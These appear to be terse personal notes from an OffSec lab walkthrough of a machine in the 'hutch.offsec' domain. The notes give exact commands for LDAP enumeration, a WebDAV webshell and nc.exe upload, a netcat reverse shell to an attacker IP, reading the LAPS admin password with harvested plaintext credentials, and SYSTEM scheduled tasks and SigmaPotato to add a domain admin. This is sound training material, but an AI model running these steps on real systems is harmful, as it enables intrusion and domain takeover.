port 389 ldap, 
ldap enumerate 
- ldapsearch -x -v -b "DC=hutch,DC=offsec" -H "ldap://192.168.129.122"
domain is `hutch.offsec`.
found creds in ldap dump (long dump)
tried smb, no ssh, only webdav opening
use cadaver - 

cadaver http://192.168.129.122

put /usr/share/webshells/aspx/cmdasp.aspx
put nc.exe 

The default is usually C:\\inetpub\\wwwroot

C:\\inetpub\\wwwroot\\nc.exe -e cmd.exe 192.168.45.238 443

# priv 

```
ldapsearch -v -x -D fmcsorley@HUTCH.OFFSEC -w CrabSharkJellyfish192 -b "DC=hutch,DC=offsec" -H 192.168.129.122 "(ms-MCS-AdmPwd=*)" ms-MCS-AdmPwd
```

LAPS
```
$pw = ConvertTo-SecureString "T4E@d8!/od@l36" -AsPlainText -Force

```
```
$creds = New-Object System.Management.Automation.PSCredential ("Administrator", $pw)
```
```
Invoke-Command -Computer hutchdc -ScriptBlock { schtasks /create /sc onstart /tn shell /tr C:\inetpub\wwwroot\shell.exe /ru SYSTEM } -Credential $creds
```
```
Invoke-Command -Computer hutchdc -ScriptBlock { schtasks /run /tn shell } -Credential $creds

or just use evil winrm with creds```

OR

.\\SigmaPotato "net user dav4 @ChickenN123 /add"

.\\SigmaPotato "net localgroup Administrators dav4 /add"

.\\SigmaPotato "net group \\"Domain Admins\\" dav4 /add /domain"